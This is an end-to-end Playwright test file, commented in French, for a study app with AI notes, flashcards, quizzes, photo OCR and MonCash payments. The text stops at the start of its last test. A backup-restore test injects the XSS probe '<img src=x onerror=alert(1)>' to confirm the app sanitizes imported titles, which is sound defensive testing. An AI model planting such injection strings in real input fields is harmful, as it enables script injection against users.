// Lancer : node tests/plus.e2e.js  (navigateur réel, serveur IA simulé)
const { chromium, devices } = require('playwright');
const http = require('http'), fs = require('fs'), path = require('path'), assert = require('assert');
const PUB = path.join(__dirname, '..', 'public');
const TYPES = { html: 'text/html', js: 'text/javascript', css: 'text/css', json: 'application/json', png: 'image/png', woff2: 'font/woff2' };
const shots = process.env.SHOTS;
let ocr = 0;
const srv = http.createServer((q, s) => {
  const p = new URL(q.url, 'http://x').pathname;
  if (p.startsWith('/api/')) {
    let b = ''; q.on('data', (d) => (b += d)); q.on('end', () => {
      const r = p.split('/').pop();
      const questions = [{ type: 'qcm', q: 'Q1', options: ['a', 'b', 'c', 'd'], points: 1 }];
      const out = r === 'notes' ? { notes: '## La **photosynthèse**\n- La plante capte la lumière. Elle produit du sucre.\n\n## L\'essentiel à retenir\nLa chlorophylle est verte.', cards: [{ q: 'Q un', a: 'R un' }, { q: 'Q deux', a: 'R deux' }, { q: 'Q trois', a: 'R trois' }] }
        : r === 'ocr' ? { text: 'Texte lu ' + ++ocr } : r === 'status' ? { premium: true, until: Date.now() + 9e8 }
        : r === 'quiz' ? { id: 'q' + Math.random(), questions, secondsLeft: null } : r === 'submit' ? { result: { score: 1, max: 1, details: [{ points: 1, max: 1, correct: 0, why: 'ok' }] }, answers: [0] } : {};
      s.writeHead(200, { 'content-type': 'application/json' }); s.end(JSON.stringify(out));
    }); return;
  }
  const f = path.join(PUB, p);
  if (!fs.existsSync(f) || !fs.statSync(f).isFile()) { s.writeHead(404); s.end(); return; }
  s.writeHead(200, { 'content-type': TYPES[f.split('.').pop()] || 'application/octet-stream' }); s.end(fs.readFileSync(f));
});
const COURSE = 'La photosynthèse permet aux plantes de fabriquer du sucre avec la lumière du soleil, de l\'eau et du gaz carbonique.';
(async () => {
  await new Promise((r) => srv.listen(0, r));
  const base = 'http://localhost:' + srv.address().port;
  const browser = await chromium.launch();
  const ctx = await browser.newContext({ ...devices['Pixel 7'], locale: 'fr-FR', acceptDownloads: true });
  const page = await ctx.newPage();
  const errors = [];
  page.on('pageerror', (e) => errors.push(e.message));
  page.on('dialog', (d) => d.accept());
  const shot = (n) => shots && page.screenshot({ path: `${shots}/${n}.png` });
  // PART=1 ou PART=2 : la moitié des essais, pour les lancer en même temps. À partir des photos groupées, chaque essai a son propre téléphone.
  let part = 1;
  const step = async (name, fn) => { if (name.startsWith('photos groupées')) part = 2; if (process.env.PART && Number(process.env.PART) !== part) return; try { await fn(); console.log('✓', name); } catch (e) { console.log('✗', name, '\n  ', e.message); process.exitCode = 1; } };
  await page.clock.install({ time: new Date('2026-12-26T10:00:00') });
  await page.goto(base + '/app.html');

  await step('générer puis noter les cartes', async () => {
    await page.fill('#courseTitle', 'Photosynthèse'); await page.fill('#courseText', COURSE);
    await page.click('#btnGenerate'); await page.waitForSelector('#notesTools:visible'); await shot('notes');
    await page.click('[data-sub=cards]');
    for (const r of ['hard', 'easy', 'good']) await page.click(`[data-rate=${r}]`);
    const c = await page.evaluate(() => state.courses[0].srs);
    assert.deepEqual(Object.values(c).map((x) => x.b), [0, 0, 0]);
    for (let i = 0; i < 6 && await page.isVisible('#rateRow'); i++) await page.click('[data-rate=easy]');
    assert.ok(await page.isVisible('#btnRestart')); assert.ok(!(await page.isVisible('#btnNextDue')));
  });
  await step('intervalles de révision', async () => {
    const r = await page.evaluate(() => { let s, d = 100, out = []; for (let i = 0; i < 7; i++) { s = Plus.schedule(s, 'easy', d); out.push(s.due - d); d = s.due; } const early = Plus.schedule(s, 'easy', d - 5); return { out, same: early === s, lapse: Plus.schedule(s, 'hard', d).due - d }; });
    assert.deepEqual(r, { out: [1, 3, 7, 16, 35, 70, 70], same: true, lapse: 1 });
  });
  await step('retour Android : revient au cours sans quitter', async () => {
    await page.goBack(); assert.ok(await page.isVisible('#tab-cours'));
    await page.click('#badgePlan'); assert.ok(await page.isVisible('#premiumModal'));
    await page.goBack(); assert.ok(!(await page.isVisible('#premiumModal'))); assert.ok(page.url().includes('/app.html'));
    await page.click('[data-tab=biblio]'); await page.click('#badgePlan'); await page.waitForTimeout(50);
    await page.goBack(); await page.waitForTimeout(50); assert.ok(await page.isVisible('#tab-biblio')); assert.ok(!(await page.isVisible('#premiumModal')));
    await page.goBack(); await page.waitForTimeout(50); assert.ok(await page.isVisible('#tab-cours'));
  });
  await step('le lendemain : rappel des cartes et série de jours', async () => {
    await page.clock.setFixedTime(new Date('2026-12-27T10:00:00')); await page.reload();
    const t = await page.textContent('#todayText'); assert.match(t, /1 jour de suite, 3 cartes à revoir/); await shot('accueil');
    await page.click('#btnToday'); assert.ok(await page.isVisible('#view-cards')); await shot('cartes');
    await page.click('[data-rate=easy]'); assert.equal(await page.evaluate(() => state.courses[0].queue.length), 2);
    assert.match(await page.textContent('#todayText'), /2 jours de suite, 2 cartes/);
  });
  await step('sauvegarde sans secret, restauration, pas de doublon', async () => {
    await page.evaluate(() => { store.set('ct_code', 'CT-SECRET'); });
    await page.click('[data-tab=biblio]');
    const [dl] = await Promise.all([page.waitForEvent('download'), page.click('button:has-text("Télécharger une copie")')]);
    const file = await dl.path(), raw = fs.readFileSync(file, 'utf8');
    assert.ok(!raw.includes('SECRET')); assert.equal(JSON.parse(raw).courses.length, 1);
    const inp = page.locator('#tab-biblio input[type=file]');
    const give = (s) => inp.setInputFiles({ name: 'b.json', mimeType: 'application/json', buffer: Buffer.from(s) });
    await give(raw); await page.waitForFunction(() => $('toast').textContent.includes('déjà')); assert.equal(await page.evaluate(() => state.courses.length), 1);
    await page.click('#library .mini.danger'); assert.equal(await page.evaluate(() => state.courses.length), 0);
    await give(raw); await page.waitForFunction(() => state.courses.length === 1);
    assert.equal(await page.evaluate(() => state.courses[0].srs[0].b + state.courses[0].cards.length), 4);
    await give('{"app":"autre"}'); await page.waitForFunction(() => $('toast').textContent.includes('n\'est pas une sauvegarde'));
    await give(JSON.stringify({ app: 'cahier-turbo', courses: [null, 5, { id: '<x>', title: '<img src=x onerror=alert(1)>', text: 'Économie', cards: 'non', queue: [9] }] }));
    await page.waitForFunction(() => state.courses.length === 2); assert.equal(await page.locator('#library img').count(), 0);
  });
  await step('recherche sans accents', async () => {
    await page.fill('#libSearch', 'economie'); assert.equal(await page.locator('#library .book:visible').count(), 1);
    await page.fill('#libSearch', 'zzz'); assert.ok(await page.isVisible('#libNone')); await page.fill('#libSearch', ''); await shot('cahiers');
  });
  await step('lecture à voix haute : phrases courtes', async () => {
    const s = await page.evaluate(() => Plus.sentences('Bonjour. ' + 'mot '.repeat(150)));
    assert.equal(s[0], 'Bonjour.'); assert.ok(s.every((x) => x.length <= 200)); assert.equal(s.join(' ').split(' ').length, 151);
  });
  await step('historique des notes de quiz', async () => {
    await page.evaluate(() => { state.currentId = state.courses[0].id; state.courses[0].text += ' mot'.repeat(80); store.set('ct_premium', { until: Date.now() + 9e8 }); fillEditor(); });
    await page.click('[data-tab=reviser]'); await page.click('[data-sub=quiz]');
    for (let i = 0; i < 2; i++) { await page.click('text=Commencer un quiz'); await page.click('#quizBody .opt >> nth=0'); await page.click('text=Corriger mon quiz'); await page.waitForSelector('.score'); if (!i) await page.click('text=Nouveau quiz'); }
    assert.match(await page.textContent('#quizBody'), /1\/1 → 1\/1/);
  });
  await step('partage depuis une autre appli (texte puis photo)', async () => {
    await page.evaluate(() => navigator.serviceWorker.ready); await page.reload(); await page.waitForFunction(() => navigator.serviceWorker.controller);
    const share = (kind) => page.evaluate(async (k) => {
      const f = document.createElement('form'); f.method = 'POST'; f.enctype = 'multipart/form-data'; f.action = '/share-target';
      const i = document.createElement('input'); i.name = k === 'text' ? 'text' : 'files';
      if (k === 'text') i.value = 'Texte de WhatsApp'; else { i.type = 'file'; const c = document.createElement('canvas'); c.width = c.height = 50; const b = await new Promise((r) => c.toBlob(r, 'image/png')); const d = new DataTransfer(); d.items.add(new File([b], 'é.png', { type: 'image/png' })); i.files = d.files; }
      f.append(i); document.body.append(f); f.submit();
    }, kind);
    await share('text'); await page.waitForFunction(() => typeof state !== 'undefined' && state.courses.some((c) => c.text === 'Texte de WhatsApp'));
    await share('photo'); await page.waitForFunction(() => typeof state !== 'undefined' && state.courses[0].text === 'Texte lu 1'); assert.ok(!page.url().includes('partage'));
  });
  await step('version Play Store : aucun paiement externe affiché', async () => {
    await page.goto(base + '/app.html?src=play'); await page.reload(); await page.evaluate(() => { store.del('ct_code'); store.del('ct_premium'); }); await page.click('#badgePlan');
    const t = await page.textContent('#premiumModal'); assert.doesNotMatch(t, /MonCash|gourdes|WhatsApp/); assert.ok(await page.isVisible('#codeInput'));
    const p2 = await (await browser.newContext()).newPage(); await p2.goto(base + '/app.html'); await p2.click('#badgePlan'); assert.match(await p2.textContent('#premiumModal'), /MonCash/);
    await page.click('[data-close=premiumModal]');
  });
  await step('écran Premium : contenu, étapes, problème et exemple de copie', async () => {
    const c = await browser.newContext({ ...devices['Pixel 7'], serviceWorkers: 'block' }), p = await c.newPage(); await p.goto(base + '/app.html'); await p.click('#badgePlan');
    const t = await p.textContent('#premiumModal'); for (const w of [/60 fiches/, /150 photos/, /numéro de transaction/, /pas immédiat/, /Un problème/, /Exemple inventé/]) assert.match(t, w);
    assert.ok(!(await p.isVisible('.copie .q'))); await p.click('.copie summary'); assert.ok(await p.isVisible('.copie .q'));
    assert.match(decodeURIComponent(await p.getAttribute('#premiumModal .wa', 'href')), /Numéro de transaction/);
    assert.ok(await p.evaluate(() => { const m = document.querySelector('#premiumModal .modal'); return m.scrollWidth <= m.clientWidth; }));
    await p.goto(base + '/app.html?src=play'); await p.click('#badgePlan'); assert.ok(await p.isVisible('.copie')); assert.doesNotMatch(await p.textContent('#premiumModal'), /MonCash|gourdes|WhatsApp|transaction/);
    await c.close();
  });
  await step('message d\'erreur : aucun code technique pour l\'élève', async () => {
    const m = await page.evaluate(() => explain(new ApiError('ai_busy', { why: 'busy', trace: ['3.5-flash-lite:429'] })));
    assert.equal(m, 'L\'IA est très demandée en ce moment. Attends une minute puis réessaie.');
  });
  await step('thème sombre gardé après rechargement', async () => {
    await page.click('#btnTheme'); await page.click('#btnTheme'); await page.reload();
    assert.equal(await page.evaluate(() => document.documentElement.dataset.theme), 'dark'); await shot('sombre');
    await page.click('[data-tab=biblio]'); await shot('sombre-cahiers'); await page.click('[data-tab=reviser]'); await page.click('#badgePlan'); await shot('sombre-premium'); await page.click('[data-close=premiumModal]');
  });
  await step('hors ligne : l\'appli s\'ouvre', async () => { await ctx.setOffline(true); await page.reload(); assert.ok(await page.isVisible('#offline')); await ctx.setOffline(false); });
  await step('écran de lancement : une fois, puis plus ; jamais sur un raccourci', async () => {
    const c3 = await browser.newContext({ ...devices['Pixel 7'], serviceWorkers: 'block' }), p = await c3.newPage(), there = () => p.locator('#lancement').count();
    await p.goto(base + '/app.html', { waitUntil: 'commit' }); await p.waitForSelector('#lancement');
    await p.waitForSelector('#lancement', { state: 'detached', timeout: 3000 });
    await p.reload(); assert.equal(await there(), 0);
    // Toucher pour passer : rien d'autre ne se déclenche, et le toucher suivant marche.
    let picked = 0; p.on('filechooser', () => picked++);
    const photo = await p.locator('.photo').boundingBox(), size = p.viewportSize();
    for (const [x, y] of [[photo.x + 60, photo.y + 60], [size.width / 2, size.height / 2], [size.width / 2, size.height - 25]]) {
      await p.evaluate(() => sessionStorage.clear()); await p.reload(); assert.equal(await there(), 1);
      await p.touchscreen.tap(x, y); await p.waitForTimeout(150);
      assert.equal(await there(), 0); assert.equal(picked, 0); assert.ok(await p.locator('[data-tab=cours].on').count());
    }
    await p.touchscreen.tap(size.width / 2, size.height - 25); await p.waitForSelector('[data-tab=reviser].on');
    await p.evaluate(() => sessionStorage.clear()); await p.goto(base + '/app.html?go=nouveau'); assert.equal(await there(), 0);
    await p.evaluate(() => sessionStorage.clear()); await p.emulateMedia({ reducedMotion: 'reduce' }); await p.goto(base + '/app.html'); assert.ok(!(await p.locator('#lancement').isVisible()));
    await c3.close();
  });
  await step('raccourci, page propriétaire, plus.js absent', async () => {
    await page.goto(base + '/app.html?go=nouveau'); assert.equal(await page.inputValue('#courseText'), '');
    const c2 = await browser.newContext({ serviceWorkers: 'block' }), p = await c2.newPage(); p.on('pageerror', (e) => errors.push('prop ' + e.message));
    await p.goto(base + '/prop.html'); await p.waitForSelector('#ownerModal:visible'); assert.ok(await p.locator('#btnTheme').count());
    await p.route('**/plus.js', (r) => r.abort()); await p.goto(base + '/app.html'); await p.click('[data-tab=biblio]'); assert.ok(await p.isVisible('#tab-biblio'));
  });
  await step('premier essai : exemple prêt sans appeler l\'IA', async () => {
    const c3 = await browser.newContext({ ...devices['Pixel 7'], serviceWorkers: 'block' }), p = await c3.newPage(); let calls = 0;
    p.on('pageerror', (e) => errors.push('exemple ' + e.message)); p.on('request', (r) => { if (/ct\/(notes|ocr)/.test(r.url())) calls++; });
    await p.goto(base + '/app.html'); await p.click('[data-tab=reviser]'); await p.click('text=Ajouter un cours'); assert.ok(await p.isVisible('#courseText'));
    await p.click('text=Voir un exemple'); assert.match(await p.textContent('#notesOutput'), /chlorophylle/);
    await p.click('[data-sub=cards]'); assert.match(await p.textContent('[data-rate=easy]'), /demain/); await p.click('[data-rate=easy]');
    assert.equal(await p.evaluate(() => $('jauge').value), 1); await p.click('[data-tab=cours]'); assert.ok(!(await p.isVisible('#welcome'))); assert.equal(calls, 0);
  });
  await step('exemple complet sans Premium : quiz à faire, examen corrigé, tuteur, aucune demande à l\'IA', async () => {
    const c = await browser.newContext({ ...devices['Pixel 7'], locale: 'fr-FR', serviceWorkers: 'block' }), p = await c.newPage(), calls = [];
    p.on('pageerror', (e) => errors.push('exemple ' + e.message)); p.on('dialog', (d) => d.accept()); p.on('request', (r) => { const m = r.url().match(/ct\/(notes|ocr|quiz|exam|submit|attempt|chat)$/); if (m) calls.push(m[1]); });
    const snap = (n) => shots && p.screenshot({ path: `${shots}/${n}.png`, fullPage: true });
    await p.goto(base + '/app.html?go=1'); await p.click('text=Voir un exemple'); assert.equal(await p.locator('.lock:visible').count(), 0, 'cadenas sur l\'exemple');
    await p.click('[data-sub=quiz]'); assert.equal(await p.locator('#quizBody .q').count(), 8); await snap('exemple-quiz');
    // Une bonne réponse, sept mauvaises : la note vient des réponses de l'étudiant.
    const key = await p.evaluate(() => current().quiz.key.map((k) => k.correct));
    for (let i = 0; i < 8; i++) await p.locator('#quizBody .q').nth(i).locator('.opt').nth(i ? (key[i] + 1) % 4 : key[0]).click();
    await p.click('text=Corriger mon quiz'); await p.waitForSelector('#quizBody .score'); assert.match(await p.innerText('#quizBody .score'), /1 \/ 8/);
    assert.ok(await p.evaluate(() => { const r = document.querySelector('#quizBody .score').getBoundingClientRect(); return r.top >= 0 && r.bottom <= innerHeight; }), 'note hors de l\'écran après la correction');
    assert.equal(await p.locator('#quizBody .opt.right').count(), 8); assert.equal(await p.locator('#quizBody .opt.wrong').count(), 7); await snap('exemple-quiz-corrige');
    await p.click('#quizBody >> text=Voir Premium'); assert.ok(await p.isVisible('#premiumModal')); await p.keyboard.press('Escape'); assert.ok(await p.isVisible('#quizBody .score'), 'quiz perdu');
    // Refaire ou abandonner remet le quiz d'exemple à zéro : sans Premium, il ne doit jamais disparaître.
    for (const again of ['Refaire le quiz', 'Abandonner et recommencer']) {
      await p.click('#quizBody >> text=' + again); assert.equal(await p.locator('#quizBody .q').count(), 8, again); assert.equal(await p.locator('#quizBody input:checked').count(), 0); assert.equal(await p.locator('#quizBody .score').count(), 0);
      await p.locator('#quizBody .opt').first().click();
    }
    await p.click('[data-sub=exam]'); assert.match(await p.innerText('#examBody .score'), /14 \/ 20/); assert.equal(await p.locator('#examBody .q').count(), 17); assert.ok(!(await p.isVisible('#examTimer'))); await snap('exemple-examen');
    const [pts, max, score] = await p.evaluate(() => { const { details: d, score } = current().exam.result; return [d.reduce((n, x) => n + x.points, 0), d.reduce((n, x) => n + x.max, 0), score]; }); assert.deepEqual([pts, max], [score, 20]);
    await p.click('[data-sub=tutor]'); assert.equal(await p.locator('#chat .bubble').count(), 3); await snap('exemple-tuteur');
    await p.fill('#chatInput', 'Et la nuit ?'); await p.click('#chatSend'); assert.ok(await p.isVisible('#premiumModal'), 'le tuteur reste Premium'); await p.keyboard.press('Escape');
    await p.evaluate(() => { store.set('ct_ai_ok', true); generate(); }); assert.match(await p.innerText('#toast'), /déjà prêt/, 'refaire l\'exemple utiliserait l\'IA');
    // Son propre cahier : rien de l'exemple ne le suit, et le Premium reste fermé.
    await p.click('[data-tab=cours]'); await p.setInputFiles('#fileInput', { name: 'droit.txt', mimeType: 'text/plain', buffer: Buffer.from(COURSE) }); await p.waitForFunction(() => state.courses.length === 2);
    assert.equal(await p.inputValue('#courseText'), COURSE); await p.click('[data-tab=reviser]'); assert.equal(await p.locator('.lock:visible').count(), 3); await p.click('[data-sub=quiz]'); assert.ok(await p.isVisible('#premiumModal')); await p.keyboard.press('Escape');
    assert.deepEqual(calls, []);
    // Texte de l'exemple remplacé à la main, puis nouvelle fiche : le quiz et l'examen d'exemple partent.
    await p.evaluate(() => { store.set('ct_ai_ok', true); openCourse(state.courses[1].id); }); await p.fill('#courseText', COURSE + ' ' + COURSE); await p.click('#btnGenerate'); await p.waitForFunction(() => current().source === current().text);
    assert.deepEqual(await p.evaluate(() => ['example', 'quiz', 'exam', 'chat'].filter((k) => current()[k])), []); await c.close();
  });
  await step('clavier : importer un fichier est accessible', async () => { await page.focus('#fileInput'); assert.equal(await page.evaluate(() => document.activeElement.id), 'fileInput'); });
  await step('police du titre chargée, aucun texte de bouton coupé', async () => {
    const r = await page.evaluate(async () => { await document.fonts.ready; return { font: document.fonts.check('800 20px Titre'), cut: [...document.querySelectorAll('button')].filter((b) => b.checkVisibility() && (b.scrollWidth > b.clientWidth + 1 || b.scrollHeight > b.clientHeight + 1)).map((b) => b.textContent) }; });
    assert.deepEqual(r, { font: true, cut: [] });
  });
  await step('page de bienvenue : photo animée, cartes, lien vers l\'appli', async () => {
    const c4 = await browser.newContext({ ...devices['Pixel 7'], serviceWorkers: 'block' }), p = await c4.newPage();
    p.on('pageerror', (e) => errors.push('bienvenue ' + e.message));
    await p.goto(base + '/bienvenue.html'); await p.click('#declic'); await p.waitForFunction(() => document.querySelectorAll('.vol').length === 6); await p.waitForFunction(() => !document.querySelector('.vol'));
    await p.click('#carte'); await p.click('[data-n="0"]'); await p.waitForFunction(() => /newton/.test($('reponse').textContent)); assert.match(await p.textContent('#compte'), /^0 sur 5/);
    for (let i = 0; i < 5; i++) { await p.click('#carte'); await p.click('[data-n="1"]'); await p.waitForFunction(() => !$('carte').classList.contains('tournee')); }
    assert.match(await p.textContent('#compte'), /toutes/); await p.click('.une .bouton'); await p.waitForSelector('#courseText');
  });
  await step('photos groupées : une demande par groupe, limites honnêtes', async () => {
    const c5 = await browser.newContext({ ...devices['Pixel 7'], serviceWorkers: 'block' }), p = await c5.newPage(); p.on('dialog', (d) => d.accept()); let bodies = [], answer;
    p.on('pageerror', (e) => errors.push('photos ' + e.message));
    await p.route('**/api/public/ct/ocr', (r) => { const b = r.request().postDataJSON(); bodies.push(b.images ? b.images.length : 1); const [status, json] = answer(bodies.length, b); return r.fulfill({ status, json }); });
    await p.goto(base + '/app.html'); await p.evaluate(() => $('lancement')?.remove());
    const png = Buffer.from(await p.evaluate(() => { const c = document.createElement('canvas'); c.width = c.height = 40; return c.toDataURL('image/png').split(',')[1]; }), 'base64');
    const send = async (n, reply, fake) => {
      bodies = []; answer = reply; await p.evaluate(() => newCourse());
      await p.setInputFiles('#galleryInput', Array.from({ length: n }, (_, i) => ({ name: i + '.png', mimeType: 'image/png', buffer: i === fake ? Buffer.from('non') : png })));
      await p.waitForFunction(() => /photo\(s\) lue/.test($('toast').textContent) && !state.busy.has('import'));
      const r = { bodies, toast: await p.textContent('#toast'), text: await p.inputValue('#courseText'), offer: await p.isVisible('#toast .toastbtn') }; await p.evaluate(() => { $('toast').textContent = ''; }); return r;
    };
    const ok = (k) => [200, { text: 'Groupe ' + k }];
    let r = await send(7, ok); assert.deepEqual(r.bodies, [5, 2]); assert.equal(r.text, 'Groupe 1\n\nGroupe 2'); assert.match(r.toast, /^7 photo/);
    r = await send(3, ok, 1); assert.deepEqual(r.bodies, [2]); assert.match(r.toast, /^2 photo\(s\) lue\(s\) sur 3.*Photo 2/);
    r = await send(3, () => [200, { text: 'Lu', empty: 1 }]); assert.match(r.toast, /^2 photo\(s\) lue\(s\) sur 3.*1 photo\(s\) sans texte/);
    // Une photo refusée par l'IA ne fait pas perdre les autres.
    r = await send(3, (k) => (k === 1 || k === 3 ? [422, { error: 'refused' }] : ok(k))); assert.deepEqual(r.bodies, [3, 1, 1, 1]); assert.match(r.toast, /^2 photo.*Photo 2/);
    // Il reste 2 photos aujourd'hui : on lit ces 2-là, puis on explique.
    r = await send(5, (k, b) => (k === 1 ? [429, { error: 'rate_limited', window: 86400, left: 2 }] : ok(k))); assert.deepEqual(r.bodies, [5, 2]); assert.match(r.toast, /^2 photo.*Limite gratuite du jour/);
    // Site plein : ce n'est pas la limite de l'élève, et on n'insiste pas.
    r = await send(7, () => [429, { error: 'rate_limited', window: 86400, left: 0, scope: 'site' }]); assert.deepEqual(r.bodies, [5]); assert.match(r.toast, /demandes gratuites du site sont finies/); assert.doesNotMatch(r.toast, /Limite gratuite du jour/);
    assert.ok(r.offer, 'bouton Premium');
    // Photos du site finies : l'élève sait qu'il peut encore écrire son cours.
    r = await send(7, () => [429, { error: 'rate_limited', window: 86400, left: 0, scope: 'photos' }]); assert.deepEqual(r.bodies, [5]); assert.match(r.toast, /photos gratuites du site sont finies.*coller ou écrire/); assert.ok(r.offer, 'bouton Premium');
    // Groupe coupé avant 7 Mo, la limite du serveur.
    await p.evaluate(() => { photoPayload = async () => ({ mime: 'image/jpeg', data: 'A'.repeat(2.5e6) }); });
    r = await send(4, ok); assert.deepEqual(r.bodies, [2, 2]);
    await c5.close();
  });
  await step('PDF scanné : pages groupées', async () => {
    const c6 = await browser.newContext({ serviceWorkers: 'block' }), p = await c6.newPage(); const bodies = [];
    p.on('pageerror', (e) => errors.push('pdf ' + e.message)); p.on('dialog', (d) => d.accept());
    await p.route('**/api/public/ct/ocr', (r) => { bodies.push((r.request().postDataJSON().images || [1]).length); return r.fulfill({ json: { text: 'Pages ' + bodies.length } }); });
    // Le vrai lecteur (/vendor) n'est que sur le site : ici, un faux PDF de 6 pages sans texte.
    await p.route('**/vendor/pdf.min.js', (r) => r.fulfill({ contentType: 'text/javascript', body: `window.pdfjsLib = { GlobalWorkerOptions: {}, getDocument: () => ({ promise: Promise.resolve({ numPages: 6, getPage: async () => ({ getTextContent: async () => ({ items: [] }), getViewport: ({ scale }) => ({ width: 200 * scale, height: 200 * scale }), render: () => ({ promise: Promise.resolve() }) }) }) }) };` }));
    await p.goto(base + '/app.html'); await p.evaluate(() => $('lancement')?.remove());
    await p.setInputFiles('#fileInput', { name: 'scan.pdf', mimeType: 'application/pdf', buffer: Buffer.from('%PDF') });
    await p.waitForFunction(() => /Fichier importé|Impossible|Aucun/.test($('toast').textContent));
    assert.deepEqual(bodies, [5, 1]); assert.equal(await p.inputValue('#courseText'), 'Pages 1\n\nPages 2'); await c6.close();
  });
  await step('tuteur : les mots importants en gras, sans étoiles', async () => {
    const c7 = await browser.newContext({ serviceWorkers: 'block' }), p = await c7.newPage(); p.on('pageerror', (e) => errors.push('tuteur ' + e.message));
    await p.goto(base + '/app.html'); await p.evaluate(() => $('lancement')?.remove());
    const got = await p.evaluate(() => { const c = createCourse('T', 'x'); c.chat = [{ role: 'user', text: '2**3**4' }, { role: 'model', text: 'Un manteau **ductile**.\n<b>x</b>' }]; state.currentId = c.id; renderChat(); return [...document.querySelectorAll('#chat .bubble')].slice(1).map((b) => [b.textContent, b.querySelector('strong')?.textContent, !!b.querySelector('b')]); });
    assert.deepEqual(got, [['2**3**4', undefined, false], ['Un manteau ductile.\n<b>x</b>', 'ductile', false]]); await c7.close();
  });
  // Rappel, offre examens, MonCash et cadeau : chaque essai a son propre téléphone et un faux serveur.
  const JOUR = 86400000;
  const phone = async (name, replies, { url = '/app.html', seed = {} } = {}) => {
    const c = await browser.newContext({ ...devices['Pixel 7'], locale: 'fr-FR', serviceWorkers: 'block' }), p = await c.newPage(), calls = [];
    p.on('pageerror', (e) => errors.push(name + ' ' + e.message)); p.on('dialog', (d) => d.accept());
    await p.addInitScript((x) => { if (sessionStorage.getItem('semé')) return; sessionStorage.setItem('semé', '1'); for (const [k, v] of Object.entries(x)) localStorage.setItem(k, JSON.stringify(v)); }, seed);
    await p.route('**/api/public/ct/**', (r) => {
      const n = r.request().url().split('/ct/')[1], b = r.request().postDataJSON(); calls.push([n, b]);
      const out = typeof replies[n] === 'function' ? replies[n](b) : replies[n] || {};
      return r.fulfill({ status: out.error ? out.status || 400 : 200, json: out });
    });
    await p.goto(base + url); await p.evaluate(() => $('lancement')?.remove());
    return { p, c, calls, shot: (n) => shots && p.screenshot({ path: `${shots}/${n}.png` }) };
  };
  const actif = (days) => ({ seed: { ct_code: 'CT-AAAA', ct_premium: { until: Date.now() + days * JOUR - 60000 } } });
  const statut = (days) => ({ premium: true, until: Date.now() + days * JOUR - 60000 });
  await step('rappel : 5 jours avant la fin, pas à 6', async () => {
    let t = await phone('rappel6', { status: statut(6) }, actif(6)); await t.p.waitForTimeout(200); assert.ok(!(await t.p.isVisible('#renew'))); await t.c.close();
    t = await phone('rappel5', { status: statut(5), offer: { offer: null, moncash: false } }, actif(5)); await t.p.waitForSelector('#renew:visible');
    assert.equal(await t.p.textContent('#renewText'), 'Ton Premium finit dans 5 jours.'); await t.shot('rappel');
    await t.p.click('#btnRenew'); assert.match(await t.p.textContent('#pmState'), /5 jours restants.*paie maintenant/); await t.c.close();
    t = await phone('rappel1', { status: statut(1) }, actif(1)); await t.p.waitForSelector('#renew:visible'); assert.equal(await t.p.textContent('#renewText'), 'Ton Premium finit dans 1 jour.'); await t.c.close();
  });
  await step('sans réglage du propriétaire : prix normal, pas de bouton MonCash', async () => {
    const t = await phone('normal', { offer: { offer: null, moncash: false } }); await t.p.click('#badgePlan'); for (const f of ['app', 'bienvenue', 'privacy']) assert.doesNotMatch(await (await t.p.request.get(`${base}/${f}.html`)).text(), /natcash/i); await t.p.waitForTimeout(200);
    assert.equal((await t.p.textContent('.prixp strong')).trim(), '1500 gourdes pour 30 jours'); assert.ok(!(await t.p.isVisible('#payForm'))); assert.ok(!(await t.p.isVisible('#offerLine'))); await t.c.close();
  });
  await step('offre examens : 60 jours au même prix, avec la date', async () => {
    const t = await phone('offre', { offer: { offer: Date.parse('2027-06-15T23:59:59-04:00'), moncash: false } }); await t.p.click('#badgePlan'); await t.p.waitForSelector('#offerLine:visible');
    assert.equal((await t.p.textContent('.prixp strong')).trim(), '1500 gourdes pour 60 jours'); assert.match(await t.p.textContent('#offerLine'), /jusqu'au 15 juin/); assert.match(await t.p.textContent('.pay ol'), /Les 60 jours commencent/); await t.shot('offre'); await t.c.close();
  });
  const libre = { offer: null, moncash: true };
  await step('MonCash : payer, revenir, Premium actif tout seul', async () => {
    let paid = false;
    const t = await phone('moncash', { offer: libre, pay: { order: 'O1', url: base + '/privacy.html' }, paid: () => (paid ? { paid: true, code: 'CT-NEUF' } : { paid: false }), activate: () => ({ code: 'CT-NEUF', until: Date.now() + 30 * JOUR }), status: statut(30) });
    await t.p.click('#badgePlan'); await t.p.waitForSelector('#payForm:visible');
    await t.p.click('#btnPay'); assert.match(await t.p.textContent('#payMsg'), /nom de l'étudiant/);
    await t.p.fill('#payName', 'Marie'); await t.shot('moncash'); await t.p.click('#btnPay'); await t.p.waitForURL('**/privacy.html');
    await t.p.goto(base + '/app.html'); await t.p.waitForTimeout(300); assert.equal(await t.p.evaluate(() => isPremium()), false); assert.equal(await t.p.evaluate(() => store.get('ct_order').id), 'O1');
    paid = true; await t.p.reload(); await t.p.waitForFunction(() => isPremium()); assert.match(await t.p.textContent('#toast'), /Paiement reçu/); await t.p.evaluate(() => $('lancement')?.remove()); await t.shot('moncash-recu');
    assert.deepEqual(t.calls.find((c) => c[0] === 'paid')[1], { order: 'O1', student: 'Marie' }); assert.equal(await t.p.evaluate(() => store.get('ct_order', null)), null); await t.c.close();
  });
  await step('MonCash payé en avance : le code attend, puis s\'active à la fin', async () => {
    let fini = false;
    const t = await phone('avance', { offer: libre, status: () => (fini ? { premium: false, why: 'expired' } : statut(2)), paid: { paid: true, code: 'CT-SUITE' }, activate: () => ({ code: 'CT-SUITE', until: Date.now() + 30 * JOUR }) }, { seed: { ...actif(2).seed, ct_order: { id: 'O2', name: 'Marie', at: Date.now() } } });
    await t.p.waitForFunction(() => store.get('ct_order', null)?.code === 'CT-SUITE'); assert.ok(!t.calls.some((c) => c[0] === 'activate')); assert.ok(!(await t.p.isVisible('#renew')));
    await t.p.click('#badgePlan'); await t.p.waitForSelector('#payForm:visible'); assert.match(await t.p.textContent('#payMsg'), /CT-SUITE/); assert.ok(!(await t.p.isVisible('#btnPay'))); assert.doesNotMatch(await t.p.textContent('#pmState'), /paie maintenant/);
    fini = true; await t.p.reload(); await t.p.waitForFunction(() => store.get('ct_code') === 'CT-SUITE' && isPremium()); await t.c.close();
  });
  await step('MonCash en panne : message clair', async () => {
    const t = await phone('panne', { offer: libre, pay: { error: 'pay_error', status: 503 } }); await t.p.click('#badgePlan'); await t.p.fill('#payName', 'Marie'); await t.p.click('#btnPay');
    await t.p.waitForFunction(() => /MonCash ne répond pas/.test($('payMsg').textContent)); assert.ok(await t.p.isEnabled('#btnPay')); await t.c.close();
  });
  await step('version Play Store : ni prix, ni offre, ni paiement', async () => {
